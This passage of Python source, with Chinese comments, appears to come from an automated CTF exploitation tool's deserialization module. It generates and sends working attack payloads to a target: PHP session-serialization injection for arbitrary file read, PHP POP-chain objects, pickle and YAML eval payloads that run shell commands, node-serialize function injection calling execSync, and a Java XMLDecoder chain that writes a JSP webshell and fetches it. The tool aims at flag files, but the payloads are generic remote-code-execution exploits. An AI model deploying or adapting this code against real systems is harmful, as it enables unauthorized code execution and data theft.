        "/flag", "/flag.txt", "flag", "/fl1g", "/var/www/html/flag",
    ]

    def _sess_inject(self) -> None:
        """extract($_POST) + filter(serialize($_SESSION)) + unserialize 家族:
        preg_replace 把词从序列化串里删掉 → 长度前缀失配 → 值区吞掉"被强制覆盖"
        的键元素, 注入区伪造新元素把目标键指到 base64 文件路径 → 任意文件读取。
        布局 [A(全删词) | win键(被强制值,被吞) | B(注入)], 键名/词表/长度全来自源码。"""
        text = ""
        sample = self.cfg.url
        # 按"同一源文件"挖掘: 多文件混挖会把分支字面量/参数名串到别的应用上
        for name, src in self.ctx.sources.items():
            if (re.search(r"extract\s*\(\s*\$_(?:POST|REQUEST|GET)", src, re.I)
                    and "unserialize" in src
                    and re.search(r"file_get_contents\s*\(\s*base64_decode", src, re.I)):
                text = src
                sample = self._source_url(name) or self.cfg.url
                break
        if not text:
            return
        words = mine_filter_words(text)
        units = clean_deletion_units(words)
        if not units:
            return
        wm = re.search(
            r"file_get_contents\s*\(\s*base64_decode\s*\(\s*\$\w+\[\s*['\"](\w+)['\"]",
            text, re.I)
        if not wm:
            return
        win_key = wm.group(1)
        f_lens: List[int] = []
        for m in re.finditer(
                r"\$\w+\[\s*['\"]%s['\"]\s*\]\s*=\s*([^;]+);" % re.escape(win_key), text):
            n = static_expr_len(m.group(1))
            if n and n not in f_lens:
                f_lens.append(n)
        if not f_lens:
            f_lens = [12, 20, 32, 40]
        am = re.search(r"\bserialize\s*\(\s*\$(\w+)", text)
        arr = am.group(1) if am else "_SESSION"
        pm = re.search(
            r"\$\w+\s*=\s*@?\$_(?:GET|POST|REQUEST)\s*\[\s*['\"](\w+)['\"]", text)
        gparam = pm.group(1) if pm else ""
        ui = text.find("unserialize")
        branch = last_branch_literal(text, ui) if ui > 0 else ""
        by_len = {len(w): w for w in units}
        queue = list(self.SESS_READ_TARGETS)
        qi = 0
        base_kw: Dict = {}
        if branch and gparam:
            base_kw["params"] = {gparam: branch}
        base_r = self.ctx.get(sample, **base_kw)
        base_text = (base_r.text if base_r is not None else "") or ""
        self.log.info(f"session 注入链: 过滤词 {words}, 强制值长度 {f_lens}, "
                      f"分支 {branch or '-'}@{gparam or '-'}")
        while qi < len(queue):
            target = queue[qi]
            qi += 1
            b64 = base64.b64encode(target.encode()).decode()
            for f in f_lens:
                if self.ctx.stopped:
                    return
                got = False
                for m_pad in (0, 1, 2, 3, 4):
                    E = '";s:%d:"%s";s:%d:"%s";s:1:"q";s:1:"r' % (
                        len(win_key), win_key, len(b64), b64)
                    L2 = len(E) + m_pad
                    bfix = ('";' + 's:%d:"%s";' % (len(win_key), win_key)
                            + 's:%d:"%s";' % (f, "F" * f)
                            + 's:1:"v";' + 's:%d:"' % L2)
                    L1 = len(bfix) + m_pad
                    combo = coin_solve([len(w) for w in units], L1)
                    if combo is None:
                        continue
                    P1 = "".join(by_len[l] for l in combo)
                    P2 = "A" * m_pad + E
                    fields = {f"{arr}[u]": P1, f"{arr}[{win_key}]": "1",
                              f"{arr}[v]": P2}
                    kw: Dict = {"data": fields}
                    kw.update(base_kw)
                    r = self.ctx.post(sample, **kw)
                    if r is None:
                        break
                    out = r.text or ""
                    self.ctx.feed(out, f"sessinject {target}")
                    # 成功判定 = 与基线有差且非空(响应常含页面本体, 空回是读取失败)
                    if not (out.strip() and out != base_text):
                        continue
                    got = True
                    if ("read", target) not in self.reported:
                        self.reported.add(("read", target))
                        self.ctx.add_finding(
                            self.label, "file",
                            f"session 注入任意文件读取: {target}",
                            payload=f"{arr}[u]={P1} {arr}[{win_key}]=<b64>",
                            evidence=out.strip()[:160])
                    from ..sourceutils import flag_paths_from_read
                    for np in flag_paths_from_read(out):
                        if np not in queue:
                            queue.append(np)
                            self.log.detail(
                                f"session 注入跟进读取: {np} (来自 {target})")
                    break
                if got:
                    break

    def _php_obj_payloads(self, classes: List[Dict]) -> List[DPayload]:
        out: List[DPayload] = []
        # 可见字符校验(is_valid 逐字符 ord 范围检查)会拒掉 NUL 字节,
        # protected/private 的 NUL 前缀载荷须用 public 键名形态再发一份
        restricted = any(PRINTABLE_GUARD_RE.search(t)
                         for t in self.ctx.sources.values())
        for cls in classes:
            gates = self._gates(cls)
            gadgets = self._gadget_values(cls)
            # 纯链目标类(无门禁无危险 sink 无 win)的单对象载荷没意义, 交给 POP 链合成;
            # 但析构里直读 flag 的类任何实例即触发, 单对象载荷要照出
            if (not gates and not gadgets
                    and not any(POP_WIN_RE.search(b) for b in cls["magics"].values())):
                continue
            defaults: Dict[str, object] = {}
            for name, (_, default) in cls["props"].items():
                if name not in gates:
                    d = self._default(default)
                    if d is not None:
                        defaults[name] = d
            # 门禁候选组合(每个门禁属性 本类型+跨类型 各一试)
            combos: List[Dict[str, object]] = [{}]
            for p in cls["props"]:
                if p in gates:
                    combos = [dict(c, **{p: v}) for c in combos for v in gates[p]]
            # 有 __wakeup 才需要虚报个数绕过(+1/+2); 没有就诚实个数
            deltas = (0, 1, 2) if "__wakeup" in cls["magics"] else (0,)

            def emit(tag: str, vals: Dict[str, object],
                     kind: str = "obj", follow: str = "") -> None:
                given = len([p for p in cls["props"] if p in vals])
                for d in deltas:
                    out.append(DPayload(
                        "php", f"{cls['name']}/{tag}/c{given + d}",
                        self._obj(cls, vals, given + d), follow=follow, kind=kind))
                    if restricted:
                        out.append(DPayload(
                            "php", f"{cls['name']}/{tag}/c{given + d}/pub",
                            self._obj(cls, vals, given + d, public_only=True),
                            follow=follow, kind=kind))

            for gi, gc in enumerate(combos[:6]):
                base = dict(defaults)
                base.update(gc)
                emit("mined" if gi == 0 else f"mined-alt{gi}", base)
                if any(p not in gates for p in cls["props"]):
                    emit("guess-admin" if gi == 0 else f"guess-admin{gi}",
                         dict(gc, **{p: "admin" for p in cls["props"]
                                     if p not in gates}))
                for gtag, gvals, gkind, gfollow in gadgets:
                    v2 = dict(base)
                    v2.update(gvals)
                    emit(gtag if gi == 0 else f"{gtag}-alt{gi}", v2, gkind, gfollow)
        return out

    def _build_payloads(self, classes: List[Dict]) -> List[DPayload]:
        # POP 链载荷排最前: 多类联动题的正解, 单对象载荷打不穿
        out = self._pop_payloads(classes)
        out += self._php_obj_payloads(classes)
        # Python: pickle __reduce__ 任意表达式(裸/base64 双形态) + yaml apply
        expr = '"%s:"+__import__("os").popen("%s").read()' % (MARK, FLAG_READ_CMD)
        for mod in ("__builtin__", "builtins"):
            out.append(DPayload("python", f"pickle-eval-{mod}",
                                "c%s\neval\n(S'%s'\ntR." % (mod, expr), enc="both"))
        yexpr = "'%s'" % expr
        out.append(DPayload("python", "yaml-apply-eval",
                            "!!python/object/apply:eval [%s]" % yexpr))
        out.append(DPayload("python", "yaml-apply-builtin-eval",
                            "!!python/object/apply:builtins.eval [%s]" % yexpr))
        out.append(DPayload("python", "yaml-apply-check-output",
                            '!!python/object/apply:subprocess.check_output '
                            '[["cat","/flag","/flag.txt","flag","flag.php"]]'))
        # Node: node-serialize `_$$ND_FUNC$$_` 函数注入
        js = ("function(){return '%s:'+require('child_process')"
              ".execSync('%s').toString()}()" % (MARK, FLAG_READ_CMD))
        out.append(DPayload("node", "ndfunc-execSync",
                            '{"x":"_$$ND_FUNC$$_%s"}' % js))
        out.append(DPayload("node", "ndfunc-mainModule",
                            '{"x":"_$$ND_FUNC$$_function(){return \'%s:\'+'
                            'global.process.mainModule.require(\'child_process\')'
                            '.execSync(\'%s\').toString()}()"}' % (MARK, FLAG_READ_CMD)))
        # Java: XMLDecoder 写 webshell 链(读 flag 的 JSP, 跟进访问)
        jsp = ('&lt;%for(String f:new String[]{"/flag","/flag.txt","flag","flag.php"})'
               '{java.io.File _f=new java.io.File(f);if(_f.exists())'
               'out.print(new String(java.nio.file.Files.readAllBytes(_f.toPath())));}%&gt;')
        xml = ('<?xml version="1.0"?><java class="java.beans.XMLDecoder">'
               '<object class="java.io.FileWriter"><string>oneshot_deser.jsp</string>'
               '<void method="write"><string>%s</string></void>'
               '<void method="close"/></object></java>' % jsp)
        out.append(DPayload("java", "xmldecoder-write-jsp", xml,
                            follow="oneshot_deser.jsp", kind="write"))
        return out

    # ---------- 发射 ----------
    @staticmethod
    def _variants(p: DPayload) -> List[str]:
        if p.enc != "both":
            return [p.value]
        return [p.value, base64.b64encode(p.value.encode()).decode()]

    def _send_payload(self, method: str, sample: str, param: str,
                      value: str) -> Optional[requests.Response]:
        # 前置条件参数: srcsolve 解出的同 URL 已知门参数(data:// 内容校验等)
        # 自动带上, 否则门后的 unserialize 点永远走不到
        cond = self.ctx.cond_for(sample) if hasattr(self.ctx, "cond_for") else {}
        if method == "POST":
            data = dict(cond)
            data[param] = value
            return self.ctx.post(sample, data=data)
        if method == "COOKIE":
            return self.ctx.get(sample, cookies={param: value})
        if cond:
            params = dict(cond)
            params[param] = value
            return self.ctx.get(sample, params=params)
        return self.ctx.get(make_query(sample, param, value))

    def _follow_write(self, p: DPayload, sample: str, followed: set) -> None:
        """写文件型载荷的跟进: 访问落盘的 webshell/JSP 取回 flag。
        去重键必须带 sink——同一载荷打多个输入点, 只有真触发写文件的那个 sink
        跟进才有产物, 按文件名全局去重会把后面成功的那次跳过。"""
        key = (sample, p.follow)
        if not p.follow or key in followed:
            return
        followed.add(key)
        dirs = [self.origin]
        d = sample.split("?")[0].rsplit("/", 1)[0]
        if d.startswith("http") and not d.endswith(self.origin.rstrip("/")):
            dirs.append(d + "/")
        for base in dirs:
            u = urljoin(base, p.follow)
            if p.kind == "write-shell":
                # 交接 rce 模块补其余密码参数; 跟进请求证实可达才进 shell_points,
                # 否则(写文件没触发/落盘失败)降级为猜测, 不去挤 rce 的可达名额
                r = self.ctx.get(make_query(u, "x", CODE_READ_PHP))
                if r is not None and r.status_code < 400:
                    self.ctx.shell_points.append(u)
                else:
                    self.ctx.shell_guesses.append(u)
            else:
                r = self.ctx.get(u)
            if r is None:
                continue
            self.ctx.feed(r.text or "", f"deser 写文件跟进 {u}")

    def _fire(self, sinks: List[Tuple[str, str, str, frozenset]],
              payloads: List[DPayload], classes: List[Dict]) -> None:
        literals = {str(v) for cls in classes for v in self._gates(cls).values()}
        by_lang: Dict[str, List[DPayload]] = {}
        for p in payloads:
            by_lang.setdefault(p.lang, []).append(p)
        followed: set = set()
        for method, param, sample, langs in sinks:
            if self.ctx.stopped:
                return
            fam: List[DPayload] = []
            for lang in sorted(langs) or list(by_lang):
                fam.extend(by_lang.get(lang, []))
            if not fam:
                self.log.detail(f"{sample} 参数 {param}: 该语言无自动载荷"
                                f"(Java gadget/ysoserial、.NET/Ruby 建议手工), 跳过")
                continue
            base_r = (self.ctx.post(sample, data={param: "1"})
                      if method == "POST" else self.ctx.cached(sample))
            for p in fam:
                if self.ctx.stopped:
                    return
                for value in self._variants(p):
                    r = self._send_payload(method, sample, param, value)
                    if r is None:
                        continue
                    text = r.text or ""
                    self.ctx.feed(text, f"deser {param}={p.label}")
                    # 执行确认: 载荷自带标记进回显 = 代码真跑了
                    if MARK in text:
                        key = ("mark", method, param, sample)
                        if key not in self.reported:
                            self.reported.add(key)
                            self.ctx.add_finding(
                                self.label, "deser",
                                f"反序列化代码执行确认({p.label}): {param} @ {sample}",
                                payload=p.value, evidence=text.strip()[:160])
                    # 载荷生效: 响应与基线不同且 门禁字面量进了回显(对象真被处理过)
                    elif (resp_diff(r, base_r)
                            and any(v and v in text for v in literals)):
                        key = ("exploit", method, param, sample)
                        if key not in self.reported:
                            self.reported.add(key)
                            self.ctx.add_finding(
                                self.label, "deser",
                                f"反序列化载荷生效({p.label}): {param} @ {sample}",
                                payload=p.value, evidence=text.strip()[:160])
                self._follow_write(p, sample, followed)
